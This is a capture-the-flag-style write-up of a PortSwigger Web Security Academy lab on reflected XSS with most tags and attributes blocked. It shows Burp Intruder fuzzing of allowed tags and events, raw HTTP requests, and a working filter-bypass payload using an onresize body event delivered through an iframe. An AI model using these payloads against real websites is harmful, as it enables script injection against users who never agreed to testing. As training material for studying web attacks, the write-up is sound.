## Lab 14 : Reflected XSS into HTML context with most tags and attributes blocked

Searched this `<img src=1 onerror=print()>` and got **"Tag is not allowed"** , means our request is getting blocked if we send xss payload.

```http
GET /?search=<img+src%3D1+onerror%3Dprint()> HTTP/2
Host: 0a3c00df042246dc809d3fff0096001b.web-security-academy.net
Cookie: session=QRmgNOuu35mvV8Llg3io9YuZTBHA8pUn
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a3c00df042246dc809d3fff0096001b.web-security-academy.net/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
```

So now i sent same request to Intruder and changed the search parameter to `<>` .And Added `§` between `<>` .

```http
GET /?search=<§§> HTTP/2
Host: 0a3c00df042246dc809d3fff0096001b.web-security-academy.net
Cookie: session=QRmgNOuu35mvV8Llg3io9YuZTBHA8pUn
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a3c00df042246dc809d3fff0096001b.web-security-academy.net/?search=hello123
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```
Then from XSS cheat sheet [XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) , I copied `Copy tags to clipboard` and pasted in `Payload configuration` by clicking `Paste` in Intruder . Then `Start Attack` .


<img width="1920" height="856" alt="body-payload" src="https://github.com/user-attachments/assets/1772a3ec-3a95-4d29-80ae-7df116283015" />

From the above image for `body` payload I got 200 response. 
So as we know the `body` parameter causing 200 response, it's correct and ready to exploit. 

---

- Now lets set a new payload in search parameter
```html
<body%20=1>
```
- The `%20` is encoding of space(` `). 

<img width="800" height="700" alt="inspect-body" src="https://github.com/user-attachments/assets/c7fde3a5-4b9a-4e7e-8eb6-903a59e36147" />

From the above image I searched for `<body%20=1>` and then found how it's actually getting stored.


Now set the `§` between `%20` and `=`, and again go to XSS cheat sheet and copy the `Copy events to clipboard` . And click `Paste` in Intruder payload configuration , and start attack.
```http
GET /?search=<body%20§§=1> HTTP/2
```

<img width="1920" height="842" alt="first-event-pic" src="https://github.com/user-attachments/assets/112f08b2-f141-4137-aeb8-7830de9d60fd" />

<img width="1920" height="848" alt="second-event-pic" src="https://github.com/user-attachments/assets/066f2b5e-c8e8-4f61-b03f-83b70e864a70" />

By the below image I got many 200 responses which will work. But I choose `onresize`, as out of the other events only this can occur payload automatically without victim intervention .


I'll use this `"><body onresize=print()>` payload , as when the site loads it automatically triggers.

By below image I also saw how it looks after sending the payload.

<img width="1117" height="845" alt="onresize-event" src="https://github.com/user-attachments/assets/622cf0d7-c4e1-4181-a5b6-9234ed3c21bf" />

Here it's only taking the `">` in `<h1>` and the rest worked as usual.`">` used for ending a parameter or else it will all get inserted in `<h1>`.

---

<img width="800" height="700" alt="URL-encoding" src="https://github.com/user-attachments/assets/33c1eaca-bc44-4007-b48e-a28595176898" />

We have to URL encode the payload or else it may not work.

Now open `Go to exploit server` in the lab ,in `Body` part I used this code
```text
<iframe src="https://your-lab-id.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

<img width="1920" height="842" alt="sending-final-payload" src="https://github.com/user-attachments/assets/e0af354b-b9ec-4cc9-ae95-c6d46ae6b583" />

Then click `Store` and click `Deliver exploit to victim`, then lab will be solved.

